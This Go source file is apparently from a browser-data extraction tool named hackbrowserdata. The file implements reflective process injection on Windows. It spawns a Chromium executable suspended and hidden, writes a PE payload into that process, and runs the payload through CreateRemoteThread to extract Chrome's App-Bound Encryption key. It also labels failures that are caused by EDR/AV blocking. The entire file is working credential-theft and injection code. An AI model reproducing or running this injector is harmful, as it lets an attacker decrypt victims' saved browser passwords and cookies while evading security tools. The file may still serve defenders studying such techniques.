//go:build windows

package injector

import (
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"runtime"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"

	"github.com/moond4rk/hackbrowserdata/internal/abe/native/bootstrap"
	"github.com/moond4rk/hackbrowserdata/internal/winapi"
)

type Reflective struct {
	WaitTimeout time.Duration
}

const (
	exportName = "Bootstrap"
	// 30s covers GoogleChromeElevationService cold-start on first call after boot.
	defaultWait             = 30 * time.Second
	terminateWait           = 2 * time.Second
	bootstrapParamFieldSize = 8
)

func (r *Reflective) Inject(exePath string, payload []byte, env map[string]string) ([]byte, error) {
	if len(payload) == 0 {
		return nil, fmt.Errorf("injector: empty payload")
	}
	if exePath == "" {
		return nil, fmt.Errorf("injector: empty exePath")
	}
	if runtime.GOARCH != "amd64" {
		return nil, fmt.Errorf("injector: only amd64 is supported (got %s)", runtime.GOARCH)
	}

	loaderRVA, err := validateAndLocateLoader(payload)
	if err != nil {
		return nil, err
	}

	restore := setEnvTemporarily(env)
	defer restore()

	pi, err := spawnSuspended(exePath)
	if err != nil {
		return nil, err
	}
	defer windows.CloseHandle(pi.Process)
	defer windows.CloseHandle(pi.Thread)

	terminated := false
	defer func() {
		if !terminated {
			_ = windows.TerminateProcess(pi.Process, 1)
			_, _ = windows.WaitForSingleObject(pi.Process, uint32(terminateWait/time.Millisecond))
		}
	}()

	payloadBase, err := writeRemotePayload(pi.Process, payload)
	if err != nil {
		return nil, err
	}
	scratchBase, err := allocateScratch(pi.Process)
	if err != nil {
		return nil, err
	}
	paramsBase, err := writeBootstrapParams(pi.Process, scratchBase)
	if err != nil {
		return nil, err
	}

	waitErr := runAndWait(pi.Process, payloadBase, loaderRVA, paramsBase, r.wait())
	if waitErr != nil && !errors.Is(waitErr, errBootstrapTimeout) {
		return nil, waitErr
	}

	// The process is still alive here, whether the thread finished or hung, so read scratch before the kill frees it.
	result, readErr := readScratch(pi.Process, scratchBase)

	_ = windows.TerminateProcess(pi.Process, 0)
	_, _ = windows.WaitForSingleObject(pi.Process, uint32(terminateWait/time.Millisecond))
	terminated = true

	if waitErr != nil {
		if readErr != nil {
			return nil, fmt.Errorf("%w (scratch unreadable: %w)", waitErr, readErr)
		}
		return nil, fmt.Errorf("%w (%s)", waitErr, formatABEError(result))
	}
	if readErr != nil {
		return nil, fmt.Errorf("injector: %w", readErr)
	}
	if result.Status != bootstrap.KeyStatusReady {
		return nil, fmt.Errorf("injector: payload did not publish key (%s)", formatABEError(result))
	}
	if len(result.Key) != bootstrap.KeyLen {
		return nil, fmt.Errorf("injector: payload signaled ready but key length is %d (want %d)",
			len(result.Key), bootstrap.KeyLen)
	}
	return result.Key, nil
}

type scratchResult struct {
	Marker  byte
	Status  byte
	ErrCode byte
	HResult uint32
	ComErr  uint32
	Key     []byte
}

func (r *Reflective) wait() time.Duration {
	if r.WaitTimeout > 0 {
		return r.WaitTimeout
	}
	return defaultWait
}

func validateAndLocateLoader(payload []byte) (uint32, error) {
	arch, err := DetectPEArch(payload)
	if err != nil {
		return 0, fmt.Errorf("injector: detect payload arch: %w", err)
	}
	if arch != ArchAMD64 {
		return 0, fmt.Errorf("injector: only amd64 payload is supported (got %s)", arch)
	}
	off, err := FindExportFileOffset(payload, exportName)
	if err != nil {
		return 0, fmt.Errorf("injector: locate %s: %w", exportName, err)
	}
	return off, nil
}

// spawnSuspended never resumes the browser's own thread, so only Bootstrap runs and no Chromium window appears.
func spawnSuspended(exePath string) (*windows.ProcessInformation, error) {
	exePtr, err := syscall.UTF16PtrFromString(exePath)
	if err != nil {
		return nil, fmt.Errorf("injector: exe path: %w", err)
	}
	si := &windows.StartupInfo{
		Cb: uint32(unsafe.Sizeof(windows.StartupInfo{})),
	}
	pi := &windows.ProcessInformation{}
	err = windows.CreateProcess(
		exePtr, nil, nil, nil,
		false,
		windows.CREATE_SUSPENDED,
		nil, nil, si, pi,
	)
	if err != nil {
		return nil, fmt.Errorf("injector: CreateProcess: %w", err)
	}
	return pi, nil
}

func writeRemotePayload(proc windows.Handle, payload []byte) (uintptr, error) {
	remoteBase, err := winapi.VirtualAllocEx(proc,
		uintptr(len(payload)),
		uint32(windows.MEM_COMMIT|windows.MEM_RESERVE),
		uint32(windows.PAGE_READWRITE),
	)
	if err != nil {
		return 0, fmt.Errorf("injector: %w", err)
	}

	var written uintptr
	if err := windows.WriteProcessMemory(proc, remoteBase, &payload[0], uintptr(len(payload)), &written); err != nil {
		return 0, fmt.Errorf("injector: WriteProcessMemory: %w", err)
	}
	if int(written) != len(payload) {
		return 0, fmt.Errorf("injector: short write to target (%d/%d)", written, len(payload))
	}
	var oldProtect uint32
	if err := windows.VirtualProtectEx(proc, remoteBase, uintptr(len(payload)), uint32(windows.PAGE_EXECUTE_READ), &oldProtect); err != nil {
		return 0, fmt.Errorf("injector: protect payload: %w", err)
	}
	// Bootstrap flushes again after mapping its sections, too late to cover its own first instruction.
	if err := winapi.FlushInstructionCache(proc, remoteBase, uintptr(len(payload))); err != nil {
		return 0, fmt.Errorf("injector: flush instruction cache: %w", err)
	}
	return remoteBase, nil
}

func allocateScratch(proc windows.Handle) (uintptr, error) {
	// Scratch gets its own RW block so the payload image can stay execute-only.
	remoteBase, err := winapi.VirtualAllocEx(proc,
		uintptr(bootstrap.ScratchSize),
		uint32(windows.MEM_COMMIT|windows.MEM_RESERVE),
		uint32(windows.PAGE_READWRITE),
	)
	if err != nil {
		return 0, fmt.Errorf("injector: allocate scratch: %w", err)
	}
	return remoteBase, nil
}

// encodeBootstrapParams uses the generated offsets, so a layout change shows as a layout.go diff, not a bad pointer.
func encodeBootstrapParams(scratchBase uintptr) ([]byte, error) {
	fields := []struct {
		offset int
		addr   uintptr
	}{
		{bootstrap.ParamScratchBase, scratchBase},
		{bootstrap.ParamLoadLibraryA, winapi.AddrLoadLibraryA()},
		{bootstrap.ParamGetProcAddress, winapi.AddrGetProcAddress()},
		{bootstrap.ParamVirtualAlloc, winapi.AddrVirtualAlloc()},
		{bootstrap.ParamVirtualProtect, winapi.AddrVirtualProtect()},
		{bootstrap.ParamNtFlushIC, winapi.AddrNtFlushInstructionCache()},
	}
	params := make([]byte, bootstrap.ParamsSize)
	for _, f := range fields {
		if f.addr == 0 {
			return nil, fmt.Errorf("injector: failed to resolve one or more bootstrap params")
		}
		if err := putBootstrapParam(params, f.offset, f.addr); err != nil {
			return nil, err
		}
	}
	return params, nil
}

func putBootstrapParam(params []byte, offset int, addr uintptr) error {
	if offset < 0 || offset > len(params)-bootstrapParamFieldSize {
		return fmt.Errorf("injector: bootstrap param offset %d out of bounds for %d-byte block", offset, len(params))
	}
	binary.LittleEndian.PutUint64(params[offset:offset+bootstrapParamFieldSize], uint64(addr))
	return nil
}

func writeBootstrapParams(proc windows.Handle, scratchBase uintptr) (uintptr, error) {
	params, err := encodeBootstrapParams(scratchBase)
	if err != nil {
		return 0, err
	}

	remoteBase, err := winapi.VirtualAllocEx(proc,
		uintptr(len(params)),
		uint32(windows.MEM_COMMIT|windows.MEM_RESERVE),
		uint32(windows.PAGE_READWRITE),
	)
	if err != nil {
		return 0, fmt.Errorf("injector: allocate bootstrap params: %w", err)
	}
	var written uintptr
	if err := windows.WriteProcessMemory(proc, remoteBase, &params[0], uintptr(len(params)), &written); err != nil {
		return 0, fmt.Errorf("injector: write bootstrap params: %w", err)
	}
	if int(written) != len(params) {
		return 0, fmt.Errorf("injector: short write to bootstrap params (%d/%d)", written, len(params))
	}
	return remoteBase, nil
}

// stillActive is STILL_ACTIVE, the exit code GetExitCodeProcess reports for a process that is still running.
const stillActive uint32 = 259

// errBootstrapTimeout marks a WAIT_TIMEOUT so Inject reads the progress marker before the process is killed.
var errBootstrapTimeout = errors.New("injector: remote Bootstrap thread timed out")

func runAndWait(proc windows.Handle, payloadBase uintptr, loaderRVA uint32, paramsBase uintptr, wait time.Duration) error {
	entry := payloadBase + uintptr(loaderRVA)
	hThread, err := winapi.CreateRemoteThread(proc, entry, paramsBase)
	if err != nil {
		// A dead target and an EDR-blocked live one need different fixes, so the error says which it was.
		var exitCode uint32
		if gecErr := windows.GetExitCodeProcess(proc, &exitCode); gecErr == nil {
			if exitCode == stillActive {
				return fmt.Errorf("injector: %w (target alive; likely EDR/AV blocking remote-thread injection)", err)
			}
			return fmt.Errorf("injector: %w (target exited with code 0x%x before injection)", err, exitCode)
		}
		return fmt.Errorf("injector: %w", err)
	}
	defer windows.CloseHandle(hThread)

	state, err := windows.WaitForSingleObject(hThread, uint32(wait/time.Millisecond))
	if err != nil {
		return fmt.Errorf("injector: WaitForSingleObject: %w", err)
	}
	switch state {
	case windows.WAIT_OBJECT_0:
		return nil
	case uint32(windows.WAIT_TIMEOUT):
		return fmt.Errorf("%w after %s", errBootstrapTimeout, wait)
	default:
		return fmt.Errorf("injector: remote Bootstrap thread wait returned 0x%x", state)
	}
}

// readScratch errs only when our own read fails; a failure the payload reports comes back in the result.
func readScratch(proc windows.Handle, scratchBase uintptr) (scratchResult, error) {
	buf := make([]byte, bootstrap.ScratchSize)
	var n uintptr
	if err := windows.ReadProcessMemory(proc, scratchBase, &buf[0], uintptr(len(buf)), &n); err != nil {
		return scratchResult{}, fmt.Errorf("read scratch: %w", err)
	}
	if int(n) != len(buf) {
		return scratchResult{}, fmt.Errorf("read scratch: short read %d/%d", n, len(buf))
	}
	result := scratchResult{
		Marker:  buf[bootstrap.MarkerOffset],
		Status:  buf[bootstrap.KeyStatusOffset],
		ErrCode: buf[bootstrap.ExtractErrCodeOffset],
		HResult: binary.LittleEndian.Uint32(buf[bootstrap.HResultOffset:]),
		ComErr:  binary.LittleEndian.Uint32(buf[bootstrap.ComErrOffset:]),
	}
	if result.Status == bootstrap.KeyStatusReady {
		key := make([]byte, bootstrap.KeyLen)
		copy(key, buf[bootstrap.KeyOffset:])
		result.Key = key
	}
	return result, nil
}

// setEnvTemporarily changes this process's env for the child to inherit, so Inject calls must not overlap.
func setEnvTemporarily(env map[string]string) func() {
	if len(env) == 0 {
		return func() {}
	}

	type prev struct {
		key   string
		value string
		set   bool
	}
	saved := make([]prev, 0, len(env))
	for k, v := range env {
		old, existed := os.LookupEnv(k)
		saved = append(saved, prev{key: k, value: old, set: existed})
		_ = os.Setenv(k, v)
	}

	return func() {
		for _, p := range saved {
			if p.set {
				_ = os.Setenv(p.key, p.value)
			} else {
				_ = os.Unsetenv(p.key)
			}
		}
	}
}
